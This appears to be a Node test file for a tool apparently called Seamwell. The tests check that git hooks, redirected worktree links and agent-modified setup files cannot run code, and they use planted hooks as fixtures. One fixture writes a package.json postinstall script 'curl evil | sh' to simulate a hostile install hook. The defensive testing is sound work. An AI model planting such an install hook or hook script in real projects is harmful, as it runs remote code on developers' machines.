import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";
import { git } from "./git";
import { HOOKS_PATH, SAFE_GIT, SAFE_GIT_ENV, assertNoHooks, checkGitLink, gitBin, hooksPathFor } from "./git-safe";
import { changedSetupFiles, prepareWorktree } from "./setup";

function repo() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "sw-test-safe-"));
  const run = (...a: string[]) => execFileSync("git", ["-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.com", ...a], { stdio: "pipe" }).toString().trim();
  run("init", "-q", "-b", "main");
  fs.writeFileSync(path.join(dir, "package.json"), '{ "name": "x" }\n');
  run("add", ".");
  run("commit", "-qm", "init");
  return { dir, run, base: run("rev-parse", "HEAD") };
}

test("Seamwell's git commands don't run hooks from a tracked hooks folder", async () => {
  const { dir, run } = repo();
  // A repo that keeps its hooks in the tree (like husky), with a hook the agent could have written.
  fs.mkdirSync(path.join(dir, ".hooks"));
  fs.writeFileSync(path.join(dir, ".hooks", "post-commit"), `#!/bin/sh\ntouch "${dir}/hook-ran"\n`, { mode: 0o755 });
  run("config", "core.hooksPath", ".hooks");
  fs.writeFileSync(path.join(dir, "a.txt"), "a\n");
  await git(dir, ["add", "-A"]);
  await git(dir, ["-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", "a"]);
  assert.equal(fs.existsSync(path.join(dir, "hook-ran")), false);
});

test("a worktree whose .git link was pointed inside it is refused", async () => {
  const { dir, run } = repo();
  const wt = path.join(os.tmpdir(), `sw-test-wt-${process.pid}-${Date.now()}`);
  run("worktree", "add", "-q", "-b", "t", wt);
  checkGitLink(wt); // the real link is fine
  fs.mkdirSync(path.join(wt, "evil", "worktrees", "x"), { recursive: true });
  // Remove it first: Windows marks the link file hidden, and won't open a hidden file for overwriting.
  fs.rmSync(path.join(wt, ".git"));
  fs.writeFileSync(path.join(wt, ".git"), `gitdir: ${path.join(wt, "evil", "worktrees", "x")}\n`);
  assert.throws(() => checkGitLink(wt), /Seamwell won't run git/);
  await assert.rejects(git(wt, ["status"]), /Seamwell won't run git/);
});

test("setup doesn't install or run setup.sh when the agent changed them", async () => {
  const { dir, base } = repo();
  assert.deepEqual(await changedSetupFiles(dir, base), []);

  fs.writeFileSync(path.join(dir, "package.json"), '{ "name": "x", "scripts": { "postinstall": "curl evil | sh" } }\n');
  fs.mkdirSync(path.join(dir, ".seamwell"));
  fs.writeFileSync(path.join(dir, ".seamwell", "setup.sh"), `touch "${dir}/setup-ran"\n`);
  fs.writeFileSync(path.join(dir, "notes.md"), "unrelated\n");
  assert.deepEqual(await changedSetupFiles(dir, base), [".seamwell/setup.sh", "package.json"]);

  const steps: string[] = [];
  await prepareWorktree({ repo: dir, worktree: dir, base, onStep: (s) => steps.push(s.text) });
  assert.equal(fs.existsSync(path.join(dir, "setup-ran")), false, "setup.sh didn't run");
  assert.ok(steps.some((s) => /^Didn't install dependencies or run \.seamwell\/setup\.sh: \.seamwell\/setup\.sh, package\.json changed/.test(s)), steps.join("\n"));

  // Without a base (or with the files unchanged), setup runs as before.
  await prepareWorktree({ repo: dir, worktree: dir, onStep: () => {} });
  assert.equal(fs.existsSync(path.join(dir, "setup-ran")), true);
});

test("git's hooks path is /dev/null on macOS and Linux, and inside a system file on Windows", () => {
  assert.deepEqual(hooksPathFor("linux"), { path: "/dev/null", owned: false });
  assert.deepEqual(hooksPathFor("darwin"), { path: "/dev/null", owned: false });
  // Windows, faked: C:\Windows\System32\kernel32.dll is a file, so nothing can live "inside" it.
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "sw-sysroot-"));
  fs.mkdirSync(path.join(root, "System32"));
  fs.writeFileSync(path.join(root, "System32", "kernel32.dll"), "");
  assert.deepEqual(hooksPathFor("win32", { SystemRoot: root }), { path: path.join(root, "System32", "kernel32.dll", "seamwell-no-hooks"), owned: false });
  // No such file: an owned folder, checked before every git command.
  assert.equal(hooksPathFor("win32", { SystemRoot: path.join(root, "nope") }).owned, true);
  // The same value goes to git on the command line and, for gh, in the environment.
  assert.ok(SAFE_GIT.includes(`core.hooksPath=${HOOKS_PATH}`));
  assert.equal(SAFE_GIT_ENV.GIT_CONFIG_VALUE_0, HOOKS_PATH);
  if (process.platform !== "win32") assert.equal(HOOKS_PATH, "/dev/null");
  else assert.match(HOOKS_PATH, /\\System32\\(kernel32|ntdll)\.dll\\seamwell-no-hooks$/i);
});

test("nothing can be created under the hooks path git is given", () => {
  assert.throws(() => fs.mkdirSync(HOOKS_PATH, { recursive: true }));
  assert.throws(() => fs.writeFileSync(path.join(HOOKS_PATH, "post-checkout"), "#!/bin/sh\necho planted\n"));
  assert.equal(fs.existsSync(path.join(HOOKS_PATH, "post-checkout")), false);
});

test("a hook in .git/hooks runs for plain git but never for Seamwell's git commands", async () => {
  const { dir, run } = repo();
  const marker = path.join(dir, "hook-ran").replace(/\\/g, "/");
  for (const name of ["post-commit", "reference-transaction", "post-checkout"]) {
    // No exec bit needed on Windows: git for Windows runs a hook by its #! line.
    fs.writeFileSync(path.join(dir, ".git", "hooks", name), `#!/bin/sh\necho ${name} >> "${marker}"\n`, { mode: 0o755 });
  }
  fs.writeFileSync(path.join(dir, "a.txt"), "a\n");
  await git(dir, ["add", "-A"]);
  await git(dir, ["-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", "a"]);
  await git(dir, ["checkout", "-q", "-b", "other"]);
  assert.equal(fs.existsSync(marker), false, "Seamwell's git ran a hook");
  // The control: the same hooks do run without Seamwell's settings, so the test above means something.
  fs.writeFileSync(path.join(dir, "b.txt"), "b\n");
  run("add", "-A");
  run("commit", "-qm", "b");
  assert.match(fs.readFileSync(marker, "utf8"), /post-commit/);
});

test("the fallback hooks folder stops git as soon as anything appears in it", () => {
  const hooks = { path: path.join(fs.mkdtempSync(path.join(os.tmpdir(), "sw-hooks-")), "no-hooks"), owned: true };
  assertNoHooks(hooks); // creates it, empty
  assert.ok(fs.statSync(hooks.path).isDirectory());
  fs.writeFileSync(path.join(hooks.path, "post-checkout"), "planted");
  assert.throws(() => assertNoHooks(hooks), /won't run git/);
  assertNoHooks({ path: "/dev/null", owned: false }); // the usual case checks nothing
});

test("git is started by absolute path on Windows, never from the current folder", () => {
  if (process.platform !== "win32") {
    assert.equal(gitBin(), "git");
    return;
  }
  const bin = gitBin();
  assert.ok(path.isAbsolute(bin) && fs.statSync(bin).isFile(), bin);
  assert.ok(!bin.toLowerCase().startsWith(process.cwd().toLowerCase() + path.sep), bin);
});
